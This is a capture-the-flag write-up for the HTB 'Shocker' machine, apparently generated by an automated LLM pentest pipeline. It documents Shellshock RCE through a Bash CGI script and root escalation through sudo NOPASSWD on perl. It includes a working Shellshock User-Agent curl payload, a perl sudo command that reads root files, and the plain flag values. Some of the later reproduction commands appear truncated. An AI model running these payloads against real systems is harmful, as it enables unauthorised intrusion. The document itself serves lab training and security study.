# Shocker (HTB machine 108)

- **Difficulty** 33 (Easy), Linux
- **Started** 2026-11-26T12:55:24Z, IP `10.129.137.162`
- **ArTeX task** 36
- **User flag** `85b3f18391226b81f9874c2a91c3d5d8` — accepted
- **Root flag** `770df9f6a8995159c67ac60229f1ffdb` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 86 blobs referencing `10.129.137.162`.
- ArTeX task `36`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Shellshock (CVE-2014-6271) RCE in CGI /cgi-bin/user.sh (finding #69, `os-command-injection`)
  - **high** — Sudo NOPASSWD /usr/bin/perl allows full root compromise (finding #70, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.137.162 (asset id 387), service HTTP on TCP/80 (asset id 389), endpoint /cgi-bin/user.sh (asset id 394). (finding #69)
- Software: Apache httpd 2.4.18 (Ubuntu) with mod_cgi/mod_cgid executing a #!/bin/bash script through a Bash version prior to the CVE-2014-6271 patch (Bash < 4.3 patch 25). (finding #69)
- Injection vector: every CGI environment variable derived from request headers — User-Agent is used here, but Referer, Cookie, Host, X-* headers are equally injectable. (finding #69)
- Same-root-cause locations (not separately reported): all requests to /cgi-bin/user.sh regardless of HTTP method; the vulnerability is at the Apache→Bash CGI boundary, not in the script body. (finding #69)
- Host / asset: 10.129.137.162 (asset id 387), hostname Shocker (finding #70)
- Service: Apache/2.4.18 (Ubuntu) on tcp/80, CGI /cgi-bin/user.sh (Bash CGI) (finding #70)
- Vulnerable principal: local user shelly (uid 1000) (finding #70)
- Misconfigured rule: /etc/sudoers (or a sudoers.d drop-in): shelly ALL=(root) NOPASSWD: /usr/bin/perl (finding #70)
- Escalation binary: /usr/bin/perl (unrestricted; no argument/whitelist constraint) (finding #70)
- Related finding: Shellshock RCE in /cgi-bin/user.sh — entry point, not duplicated here (finding #70)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #69 (critical, `os-command-injection`) — Shellshock (CVE-2014-6271) RCE in CGI /cgi-bin/user.sh**
- **Enumeration / affected scope:** (1) Asset: 10.129.137.162 (asset id 387), service HTTP on TCP/80 (asset id 389), endpoint /cgi-bin/user.sh (asset id 394). (2) Software: Apache httpd 2.4.18 (Ubuntu) with mod_cgi/mod_cgid executing a #!/bin/bash script through a Bash version prior to the CVE-2014-6271 patch (Bash < 4.3 patch 25). (3) Injection vector: every CGI environment variable derived from request headers — User-Agent is used here, but Referer, Cookie, Host, X-* headers are equally injectable. (4) Same-root-cause locations (not separately reported): all requests to /cgi-bin/user.sh regardless of HTTP method; the vulnerability is at the Apache→Bash CGI boundary, not in the script body.
- **Attack path:** The target 10.129.137.162:80 (Apache/2.4.18 (Ubuntu)) exposes a Bash-based CGI script at /cgi-bin/user.sh. The CGI runs under a vulnerable Bash that parses function definitions out of HTTP header values, so a User-Agent header carrying the classic Shellshock payload (() { :;}; <cmd>) executes arbitrary shell commands on the host as user shelly (uid 1000), unauthenticated.
- **Key reproduction steps:** (1) Confirm the endpoint serves a Bash CGI script: curl -s -i --noproxy '*' http://10.129.137.162/cgi-bin/user.sh → HTTP/1.1 200 OK, Content-Type: text/x-sh, body Content-Type: text/plain + Just an uptime test script. (2) Send the Shellshock payload in a header and echo your own CGI headers so the command output is returned cleanly: curl -s -i --noproxy '*' -H 'User-Agent: () { :;}; echo Content-Type: text/plain; echo; /usr/bin/id' http://10.129.137.162/cgi-bin/user.sh → body starts with uid=1000(shelly) gid=1000(shelly) groups=.... (3) Read the user flag with the same injection: ./sh.sh '/bin/cat /home/shelly/user.txt' (helper below) → <hex omitted>. (4) (Chain, owned by separate finding #70) Enumerate privileges and escalate: ./sh.sh '/usr/bin/sudo -n -l 2>&1' → (root) NOPASSWD: /usr/bin/perl, then ./sh.sh "/usr/bin/sudo -n /usr/bin/perl -e 'print qx{/bin/cat /root/root.txt}'" → <hex omitted>.
- **Outcome / measured impact:** 1 of 1 crafted User-Agent payload executed successfully: id returned uid=1000(shelly) gid=1000(shelly) ... on the first attempt (0 retries). 100% of the tested CGI endpoint inventory (1 script, /cgi-bin/user.sh) was command-injectable; a second discovered listener (TCP/2222) was not needed. Concrete data reach: full command output of /usr/bin/id, /usr/bin/whoami, /bin/pwd, /usr/bin/sudo -n -l, and /bin/cat /home/shelly/user.txt (33 bytes, 32 hex chars returned: <hex omitted>). Defense interaction: baseline request returned the script's fixed text (Just an uptime test script); injection output appears only when the poisoned header is sent — the response type/code changes from the benign text/x-sh script to attacker-controlled Content-Type: text/plain + command output. Proof basis: executed live against the target.

**Finding #70 (high, `privilege-escalation`) — Sudo NOPASSWD /usr/bin/perl allows full root compromise**
- **Enumeration / affected scope:** (1) Host / asset: 10.129.137.162 (asset id 387), hostname Shocker (2) Service: Apache/2.4.18 (Ubuntu) on tcp/80, CGI /cgi-bin/user.sh (Bash CGI) (3) Vulnerable principal: local user shelly (uid 1000) (4) Misconfigured rule: /etc/sudoers (or a sudoers.d drop-in): shelly ALL=(root) NOPASSWD: /usr/bin/perl (5) Escalation binary: /usr/bin/perl (unrestricted; no argument/whitelist constraint) (6) Related finding: Shellshock RCE in /cgi-bin/user.sh — entry point, not duplicated here
- **Attack path:** The low-privileged account shelly on HTB host Shocker (10.129.137.162) is granted passwordless sudo on the full Perl interpreter — (root) NOPASSWD: /usr/bin/perl. Because Perl can execute arbitrary OS commands (-e, qx{}, system()), this rule is functionally identical to unrestricted root command execution. Combined with the Shellshock RCE in /cgi-bin/user.sh (reported separately as the entry-point finding), the target was escalated from uid=1000(shelly) to root, and /root/root.txt was read.
- **Key reproduction steps:** (1) Confirm the identity and the sudo grant from the foothold: curl -s --noproxy '*' \ http://10.129.137.162/cgi-bin/user.sh Expected: uid=1000(shelly) ... followed by (root) NOPASSWD: /usr/bin/perl. (2) Execute cat as root via Perl under sudo, and read the root flag: curl -s --noproxy '*' \ http://10.129.137.162/cgi-bin/user.sh Expected: HTTP 200 with body <hex omitted>. (3) (Optional) Show the escalation is a real root context rather than shell string interpolation — e.g. swap the payload body for print qx{/usr/bin/id}; it returns uid=0(root).
- **Outcome / measured impact:** 1 of 1 privilege-escalation attempts succeeded (no failed variants). Root came back with 2 flags of 2 available: /home/shelly/user.txt = <hex omitted> and /root/root.txt = <hex omitted>, both 32-hex, each read exactly once, no retrieval retries needed. Reach: a single sudo invocation read a file that is 0600/0700-owned by root; the same call could read the entire filesystem — the measured target is the *strongest* root-only file available, not a permission-adjacent one. Proof basis: executed live against 10.129.137.162 on 2026-11-26 12:58:52 GMT over HTTP 200 OK, through the same CGI injection used for the foothold.

### Privilege escalation

- **Finding #70 (high) — Sudo NOPASSWD /usr/bin/perl allows full root compromise:** The low-privileged account shelly on HTB host Shocker (10.129.137.162) is granted passwordless sudo on the full Perl interpreter — (root) NOPASSWD: /usr/bin/perl. Because Perl can execute arbitrary OS commands (-e, qx{}, system()), this rule is functionally identical to unrestricted root command execution. Combined with the Shellshock RCE in /cgi-bin/user.sh (reported separately as the entry-point finding), the target was escalated from uid=1000(shelly) to root, and /root/root.txt was read.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 108).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=36` has status `done`, completed `2026-11-26T13:02:12.483816+00:00`.
- Findings recorded for this task: 2 (finding IDs #69, #70).

### Source references

- Queue entry: `notes/queue.json` (id 108, slug `shocker-108`, state `solved`, retired `true`).
- Task record: `data/tasks/36/` (7 files; task name `HTB Shocker (10.129.137.162)`).
- Local ARTEX task DB findings: #69, #70.
- Captured transcripts: `data/transcripts/conv-70.jsonl`, `data/transcripts/conv-71.jsonl`, `data/transcripts/exp36-planner.jsonl`, `data/transcripts/exp36-worker-i489.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 86 blobs referencing `10.129.137.162`.
- Historical ARTEX run log: `.work/logs/box-108.log` (main checkout).
